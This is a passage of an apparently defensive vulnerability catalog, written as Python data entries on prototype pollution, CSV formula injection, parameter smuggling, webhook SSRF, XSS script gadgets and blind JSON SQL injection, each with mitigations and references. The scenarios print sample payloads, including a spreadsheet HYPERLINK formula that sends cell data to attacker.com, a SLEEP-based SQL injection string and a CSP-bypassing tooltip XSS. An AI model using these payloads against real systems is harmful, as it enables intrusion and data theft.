            "polluted, it remains so for the lifetime of the process, affecting all "
            "subsequent requests. An attacker can systematically disable security "
            "features, escalate privileges, or gain a shell on the server. Detection "
            "is also difficult as the vulnerability might be triggered in a completely "
            "different part of the code than where the pollution occurred."
        ),
        "mitigations": [
            "Use secure alternatives for object merging like 'lodash.merge' with protection enabled or native 'Object.assign()'",
            "Disable the 'extended' mode in Express's 'body-parser' if you do not need nested objects",
            "Implement a global check to strip '__proto__', 'constructor', and 'prototype' from all incoming JSON and query parameters",
            "Run the application with the '--disable-proto=delete' or '--disable-proto=throw' flag in newer Node.js versions",
            "Use 'Map' instead of plain objects for dynamic key-value storage where possible",
        ],
        "cwe_ids": ["CWE-1321"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker sends a POST request with JSON body: '{ \"__proto__\": { \"admin\": true } }'. "
            "The app merges this into a session object. Now, every object in the app has "
            "'admin: true'. A check like 'if (user.admin)' now always evaluates to true, "
            "giving the attacker administrative access to the entire application."
        ),
        "references": [
            "https://research.securitum.com/prototype-pollution-rce-kibana-cve-2019-7609/",
            "https://portswigger.net/daily-swig/prototype-pollution-the-dangerous-and-underrated-vulnerability-impacting-javascript-applications",
        ],
        "tags": ["prototype-pollution", "nodejs", "express", "server-side", "rce"],
    },
    {
        "slug": "csv-injection-via-formula-exfiltration",
        "title": "CSV Injection via Formula Exfiltration",
        "category_slug": "web",
        "parent_slug": "csv-formula-injection",
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "CSV Injection (or Formula Injection) occurs when an application exports user-supplied "
            "data into a CSV file without proper sanitization. If a cell value starts with an "
            "equals sign (=), plus (+), minus (-), or at symbol (@), spreadsheet applications "
            "like Excel or Google Sheets will interpret it as a formula. An attacker can use "
            "formulas like '=DDE()' or '=HYPERLINK()' to execute commands on the victim's "
            "machine or exfiltrate data from the spreadsheet to an external server when the "
            "victim opens the exported CSV file."
        ),
        "impact": (
            "The primary impact is on the user who downloads and opens the CSV file. This can "
            "lead to Remote Code Execution (RCE) on the user's workstation if they approve "
            "DDE prompts, or silent data exfiltration where sensitive information from other "
            "cells in the spreadsheet is sent to an attacker-controlled URL. It is a "
            "common way to target administrators who export user lists or financial "
            "reports for offline analysis."
        ),
        "mitigations": [
            "Ensure that no cell in the exported CSV file starts with '=', '+', '-', or '@'",
            "Prepend a single quote (') to any cell value that begins with a formula trigger character",
            "Properly escape and quote all fields in the CSV export according to RFC 4180",
            "Educate users about the risks of opening CSV files from untrusted sources and clicking through security prompts",
            "Consider using safer export formats like PDF or strictly controlled XLSX instead of raw CSV",
        ],
        "cwe_ids": ["CWE-1236"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker registers with the name '=HYPERLINK(\"http://attacker.com/log?data=\"&A2,\"Click for more info\")'. "
            "When an admin exports the user list to CSV and opens it in Excel, the cell "
            "displays a link. If the admin clicks it, the content of cell A2 (possibly "
            "another user's email or sensitive ID) is sent to the attacker's server."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/CSV_Injection",
            "https://www.we45.com/blog/spreadsheet-injection-a-highly-underestimated-vulnerability",
        ],
        "tags": ["csv-injection", "excel", "formula-injection", "data-exfiltration", "client-side"],
    },
    {
        "slug": "http-parameter-smuggling-to-bypass-waf",
        "title": "HTTP Parameter Smuggling to Bypass WAF",
        "category_slug": "web",
        "parent_slug": "http-parameter-pollution",
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "HTTP Parameter Smuggling (a variant of HPP) exploits differences in how a WAF and a "
            "backend server parse multiple occurrences of the same parameter. If a WAF only "
            "inspects the first occurrence of a parameter but the backend uses the last one "
            "(or vice versa), an attacker can hide a malicious payload in the occurrence "
            "that the WAF ignores. This can also apply to different parsing behaviors "
            "between JSON and URL-encoded formats if the application accepts both."
        ),
        "impact": (
            "Successful parameter smuggling allows an attacker to bypass WAF rules intended "
            "to prevent common attacks like SQL Injection, XSS, or Path Traversal. By "
            "smuggling the payload, the attacker ensures that the WAF sees a 'clean' "
            "request while the backend executes the 'dirty' one. This undermines the "
            "security provided by the WAF and exposes the application's underlying "
            "vulnerabilities."
        ),
        "mitigations": [
            "Ensure the WAF and backend server use the same logic for handling duplicate parameters (e.g., both use first, both use last, or both reject)",
            "Configure the WAF to reject any request containing duplicate parameters with the same name",
            "Use a strict schema for all API inputs and reject any unexpected or redundant parameters",
            "Perform all security-critical validation and sanitization on the backend, never relying solely on the WAF",
            "Monitor logs for requests where the WAF and backend might have interpreted inputs differently",
        ],
        "cwe_ids": ["CWE-88"],
        "owasp_refs": ["A04:2021"],
        "cve_ids": [],
        "scenario": (
            "A WAF blocks any request containing 'UNION SELECT' in the 'id' parameter. An "
            "attacker sends 'GET /api/user?id=1&id=UNION SELECT 1,2,3'. The WAF "
            "only checks the first 'id=1' and lets the request pass. The backend "
            "Node.js server concatenates both or takes the last one, resulting in "
            "the execution of the SQL injection payload."
        ),
        "references": [
            "https://owasp.org/www-project-top-ten/2017/A1_2017-Injection",
            "https://www.imperva.com/learn/application-security/http-parameter-pollution/",
        ],
        "tags": ["hpp", "waf-bypass", "parameter-smuggling", "injection", "bypass"],
    },
    {
        "slug": "webhook-ssrf-with-internal-port-scanning",
        "title": "Webhook SSRF with Internal Port Scanning",
        "category_slug": "web",
        "parent_slug": "ssrf",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "description": (
            "Applications that allow users to register webhooks (URLs that the server will notify "
            "when an event occurs) are prime targets for SSRF. If the application does not "
            "strictly validate the provided URL, an attacker can point it to internal "
            "network addresses (like 127.0.0.1, 10.0.0.x, or 169.254.169.254). By "
            "systematically registering webhooks for different ports on internal IPs and "
            "observing the application's behavior (e.g., response time, error messages, or "
            "whether the webhook is marked as 'failed'), the attacker can perform an "
            "internal port scan from the server's perspective."
        ),
        "impact": (
            "This vulnerability allows an attacker to map the internal network of the "
            "organization, identifying hidden services like databases, management "
            "consoles (e.g., Redis, Memcached, Jenkins), and cloud metadata endpoints. "
            "Once an internal service is identified, the attacker can use the SSRF to "
            "interact with it, potentially leading to data theft, service disruption, "
            "or full Remote Code Execution if a vulnerable internal service is found."
        ),
        "mitigations": [
            "Implement a strict whitelist of allowed domains and protocols for webhook URLs",
            "Prohibit the use of IP addresses in webhook URLs; require a resolvable public hostname",
            "Use a dedicated, isolated 'egress' proxy for all outbound webhook requests and restrict its access to internal ranges",
            "Validate the resolved IP address of the webhook hostname and reject it if it falls within private or reserved ranges (RFC 1918)",
            "Limit the rate and frequency of webhook registrations and executions to prevent abuse",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["A10:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker registers a webhook for 'http://127.0.0.1:6379'. If the application "
            "returns an error saying 'Connection refused' quickly, the attacker knows "
            "Redis is not on that port. If it takes longer or returns a 'Invalid response' "
            "error, the attacker confirms a service is listening there and can then "
            "attempt to send Redis commands via the SSRF."
        ),
        "references": [
            "https://portswigger.net/web-security/ssrf",
            "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html",
        ],
        "tags": ["ssrf", "webhooks", "port-scanning", "internal-network", "reconnaissance"],
    },
    {
        "slug": "xss-via-script-gadgets-in-client-side-frameworks",
        "title": "XSS via Script Gadgets in Client-Side Frameworks",
        "category_slug": "web",
        "parent_slug": "xss",
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Script Gadgets are legitimate pieces of JavaScript code within a framework (like "
            "Angular, React, or Vue) or a library (like Bootstrap or jQuery) that can be "
            "abused to execute arbitrary code. Even if a site has a strong Content Security "
            "Policy (CSP) that blocks inline scripts, an attacker might be able to find an "
            "HTML injection point that is not directly executable but is processed by a "
            "client-side framework. The framework then 'executes' the gadget based on the "
            "injected HTML, effectively bypassing the CSP and resulting in XSS."
        ),
        "impact": (
            "The impact is the same as traditional XSS, but it is much harder to prevent "
            "using standard methods like CSP. It allows an attacker to execute JavaScript "
            "in the victim's session, leading to session hijacking, data theft, and "
            "unauthorized actions. This vulnerability highlights the importance of "
            "treating all HTML injection points as dangerous, even those that seem "
            "harmless under a strict CSP."
        ),
        "mitigations": [
            "Regularly update all client-side frameworks and libraries to their latest secure versions",
            "Implement a strict 'trusted-types' policy to prevent insecure string-to-HTML conversions",
            "Use a CSP that specifically restricts the loading of framework libraries if they are not needed on certain pages",
            "Thoroughly sanitize all user-supplied data reflected in the HTML, regardless of whether a CSP is present",
            "Review the codebase for known 'gadget' patterns in used libraries (e.g., certain data attributes in Bootstrap)",
        ],
        "cwe_ids": ["CWE-79"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "A site uses a strict CSP and a version of Bootstrap that has a gadget in the "
            "tooltips component. An attacker finds a way to inject: '<div data-toggle=\"tooltip\" "
            "data-html=\"true\" title=\"<script>alert(1)</script>\">'. When the user "
            "hovers over this div, Bootstrap's tooltip logic parses the 'title' attribute "
            "as HTML and injects it into the DOM, executing the script despite the CSP."
        ),
        "references": [
            "https://www.blackhat.com/docs/us-17/materials/us-17-Kekic-Script-Gadgets-Reshaping-The-Landscape-Of-XSS-In-Modern-Web-Apps.pdf",
            "https://google.github.io/trusted-types/dist/generator/",
        ],
        "tags": ["xss", "script-gadgets", "csp-bypass", "javascript-frameworks", "bypass"],
    },
    {
        "slug": "blind-sql-injection-via-json-payload",
        "title": "Blind SQL Injection via JSON Payload",
        "category_slug": "web",
        "parent_slug": "sqli",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "description": (
            "Modern applications frequently communicate using JSON. If a backend server "
            "parses a JSON object and uses its values directly in a SQL query without "
            "proper parameterization, it is vulnerable to SQL injection. In a blind "
            "scenario, the application does not return any data or error messages "
            "directly. Instead, the attacker must infer the database content by "
            "observing differences in the application's response (e.g., 'Success' "
            "vs 'Failure' messages) or by using time-delay functions (like SLEEP() or "
            "pg_sleep()) to confirm the truth of an injected condition."
        ),
        "impact": (
            "Blind SQL injection allows an attacker to exfiltrate the entire database "
            "content, including user credentials, personal information, and business "
            "secrets, albeit more slowly than direct SQLi. It can also be used to "
            "bypass authentication, modify data, and in some database configurations, "
            "achieve Remote Code Execution on the database server. Because it occurs "
            "within JSON payloads, it is sometimes missed by simple WAF rules that "
            "only scan traditional URL parameters."
        ),
        "mitigations": [
            "Use parameterized queries (prepared statements) for all database interactions, regardless of the input format",
            "Avoid building SQL queries by concatenating strings from parsed JSON objects",
            "Implement a strong WAF that is capable of deep inspection of JSON payloads for SQLi patterns",
            "Apply strict schema validation to all incoming JSON to ensure that fields contain only expected data types and formats",
            "Monitor database query logs for unusual patterns or the use of time-delay functions",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": [],
        "scenario": (
            "An API endpoint '/api/login' accepts '{ \"username\": \"admin\", \"password\": \"...\" }'. "
            "The backend uses: 'SELECT * FROM users WHERE username = \"' + body.username + '\" ...'. "
            "An attacker sends: '{ \"username\": \"admin' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)--\", ... }'. "
            "The 5-second delay confirms the injection point, which the attacker then uses "
            "to extract the password character by character."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/SQL_Injection",
            "https://portswigger.net/web-security/sql-injection/blind",
        ],
        "tags": ["sqli", "blind", "json", "api-security", "time-based"],
    },
]
